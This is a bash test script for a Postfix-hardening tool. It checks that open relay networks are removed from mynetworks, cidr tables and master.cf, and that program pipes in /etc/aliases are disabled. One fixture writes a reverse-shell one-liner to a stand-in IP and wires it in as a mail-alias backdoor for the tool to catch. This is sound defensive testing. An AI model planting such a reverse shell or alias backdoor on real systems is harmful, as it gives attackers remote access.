#!/usr/bin/env bash
# 110-apps-desktop.sh: an open Postfix relay is found in mynetworks, in the files it names and in master.cf, the office's
# networks stay; in /etc/aliases only the program goes, the people keep their mail. The real postfix when it is installed,
# stand-ins otherwise. Runs as root in a container.
if (( EUID != 0 )); then echo "apps-postfix: needs root - tests/run-tests.sh runs it in a container"; exit 0; fi
[[ -f /.dockerenv || -f /run/.containerenv || ${CP_TEST_SANDBOX:-} == 1 ]] || { echo "run it in a container"; exit 2; }
command -v python3 >/dev/null || { echo "apps-postfix: python3 not installed - skipped"; exit 0; }
REPO=$(cd "$(dirname "$0")/../.." && pwd)
pass=0 fail=0
eq() { if [[ $2 == "$3" ]]; then pass=$((pass+1)); else fail=$((fail+1)); echo "FAIL $1: want '$2' got '$3'"; fi; }
W=$(mktemp -d); cp -r "$REPO/." "$W/"; mkdir -p "$W/stub" "$W/st" /etc/postfix; M=/etc/postfix/main.cf; REAL=0
dpkg -s postfix 2>/dev/null | grep -q 'ok installed' && REAL=1
printf '#!/bin/sh\n[ "$1" = reload ] && command -v postqueue >/dev/null && postfix reload >/dev/null 2>&1\nexit 0\n' >"$W/stub/systemctl"
if (( ! REAL )); then
  cat >"$W/stub/postconf" <<'S'
#!/bin/bash
f=/etc/postfix/main.cf; m=/etc/postfix/master.qa
case $1 in
  -e) k=${2%% =*}; grep -v "^$k = " $f >$f.n; cat $f.n >$f; rm $f.n; echo "$2" >>$f ;;
  -h|-nh) sed -n "s/^$2 = //p" $f ;;
  -hx) v=$(sed -n "s/^$2 = //p" $f); n=$(sed -n 's/^site_nets = //p' $f); echo "${v//\$site_nets/$n}" ;;
  -n) cat $f ;;
  -P) if [[ ${2:-} == *=* ]]; then grep -v "^${2%%=*} = " $m >$m.n; echo "${2%%=*} = ${2#*=}" >>$m.n; mv $m.n $m; else cat $m 2>/dev/null; fi ;;
  -PX) grep -v "^$2 = " $m >$m.n; mv $m.n $m ;;
esac
exit 0
S
  printf '#!/bin/sh\nexit 0\n' >"$W/stub/postfix"; cp "$W/stub/postfix" "$W/stub/newaliases"
fi
chmod 755 "$W"/stub/*; export PATH="$W/stub:$PATH" CP_STATE_DIR="$W/st"
run() { { cat "$REPO/config.conf.example"; printf 'FORENSICS_DONE="yes"\nREQUIRED_SERVICES=(postfix)\n%s\n' "$2"; } >"$W/config.conf"; chmod 600 "$W/config.conf"
        (cd "$W" && CP_TS=$1 bash ./110-apps-desktop.sh --apply </dev/null >"$W/out" 2>&1); }
nets() { postconf -hx mynetworks; }
(( REAL )) && postconf -e 'inet_protocols = ipv4' 'mydestination = localhost' || echo 'smtpd_banner = hall' >$M
postconf -e 'smtpd_helo_required = yes'; postconf -e 'disable_vrfy_command = yes'
postconf -e 'mynetworks = 127.0.0.0/8, 10.20.0.0/24, 0.0.0.0/0'; run q1 ''
eq "the open network goes, the office's stays" "127.0.0.0/8 [::ffff:127.0.0.0]/104 [::1]/128 10.20.0.0/24" "$(nets)"
eq "what may still send is named at the end of the run" 1 "$(grep -c '10.20.0.0/24 - compare' "$W/st/cp-warn-q1.txt")"
s=$(cat $M); run q2 ''; eq "second run changes nothing" "$s 1" "$(cat $M) $(grep -c 'OK\] postfix mynetworks is not open' "$W/out")"
printf '# office\n10.20.0.0/24 OK\n0.0.0.0/0 OK\n' >/etc/postfix/nets.cidr; postconf -e 'mynetworks = 127.0.0.0/8 cidr:/etc/postfix/nets.cidr'; run q3 ''
eq "a cidr table: its open line goes, the table stays in use" "127.0.0.0/8 cidr:/etc/postfix/nets.cidr 10.20.0.0/24 OK" "$(nets) $(grep -v '^#' /etc/postfix/nets.cidr)"
printf '10.20.0.0/24 0.0.0.0/0\n::/0\n' >/etc/postfix/nets; postconf -e 'mynetworks = /etc/postfix/nets'; run q4 ''
eq "a plain list of networks" "10.20.0.0/24" "$(grep -v '^#' /etc/postfix/nets)"
postconf -e 'site_nets = 0.0.0.0/0, 10.20.0.0/24'; postconf -e 'mynetworks = $site_nets'; run q5 ''
eq "a name for the networks" "10.20.0.0/24" "$(nets | tr ' ' '\n' | grep -v 127 | grep -v ::1)"
postconf -e 'mynetworks = 127.0.0.0/8'
if (( REAL )); then postconf -P 'smtp/inet/mynetworks=0.0.0.0/0'; else echo 'smtp/inet/mynetworks = 0.0.0.0/0' >/etc/postfix/master.qa; fi
run q6 ''; eq "a service with its own list in master.cf" 0 "$(postconf -P | grep -c mynetworks)"
if (( REAL )); then postconf -P 'smtp/inet/mynetworks=10.20.0.0/24,0.0.0.0/0'; else echo 'smtp/inet/mynetworks = 10.20.0.0/24,0.0.0.0/0' >/etc/postfix/master.qa; fi
run q6b ''; eq "a service's own list keeps the office" "smtp/inet/mynetworks = 10.20.0.0/24" "$(postconf -P | grep mynetworks)"
if (( REAL )); then postconf -PX smtp/inet/mynetworks; else : >/etc/postfix/master.qa; fi
printf '#!/bin/sh\ncat >/dev/null\n' >/usr/local/bin/qa-copy; chmod 755 /usr/local/bin/qa-copy; mkdir -p /opt/qa; cp /usr/local/bin/qa-copy /opt/qa/collect
cat >/etc/aliases <<'A'
# hall mail
postmaster: root
support: alice, bob, "|/usr/local/bin/qa-copy --all, now"
root: \root, "|/usr/local/bin/qa-copy"
decode: "|/usr/local/bin/qa-copy"
desk: "|/bin/sh /opt/qa/collect"
events: carol,
  "|/opt/qa/collect",
  dave
notes: "|/bin/cat"
relay: "|/opt/qa/out"
A
printf '#!/bin/sh\nbash -i >& /dev/tcp/203.0.113.7/4444 0>&1\n' >/opt/qa/out; chmod 755 /opt/qa/out
echo old >/var/tmp/qa-archive; echo 'archive: "|/bin/sh -c '"'cat >> /var/tmp/qa-archive'"'"' >>/etc/aliases
run q7 ''
eq "the people of an alias keep their mail" "support: alice, bob" "$(grep '^support' /etc/aliases)"
eq "a backslash in the line" 'root: \root' "$(grep '^root' /etc/aliases)"
eq "nothing but the program: commented out when it is a backdoor or the decode address" 2 "$(grep -cE '^# disabled by cp scripts: (decode|relay): ' /etc/aliases)"
eq "... and left when it may be the business's own" 'desk: "|/bin/sh /opt/qa/collect"' "$(grep '^desk:' /etc/aliases)"
eq "a list over several lines" "events: carol, dave|notes: \"|/bin/cat\"" "$(sed -n '/^events/,/^notes/p' /etc/aliases | paste -sd'|')"
eq "a file that a packaged program writes is no program" 1 "$(grep -c '^archive: ' /etc/aliases)"
eq "each one is named at the end of the run" 6 "$(grep -c '/etc/aliases: mail for' "$W/st/cp-warn-q7.txt")"
s=$(cat /etc/aliases); run q8 ''; eq "aliases: second run changes nothing" "$s 0" "$(cat /etc/aliases) $(grep -c 'CHANGED\] /etc/aliases' "$W/out")"
(( REAL )) && eq "postfix agrees" 'alice, bob root' "$(postalias -q support /etc/aliases) $(postalias -q root /etc/aliases)"
rm -rf /opt/qa /usr/local/bin/qa-copy /var/tmp/qa-archive; (( REAL )) || rm -rf /etc/postfix /etc/aliases
(( fail )) && grep -E 'ERROR|command not found' "$W/out"
echo "apps-postfix: $pass passed, $fail failed"; (( fail == 0 ))
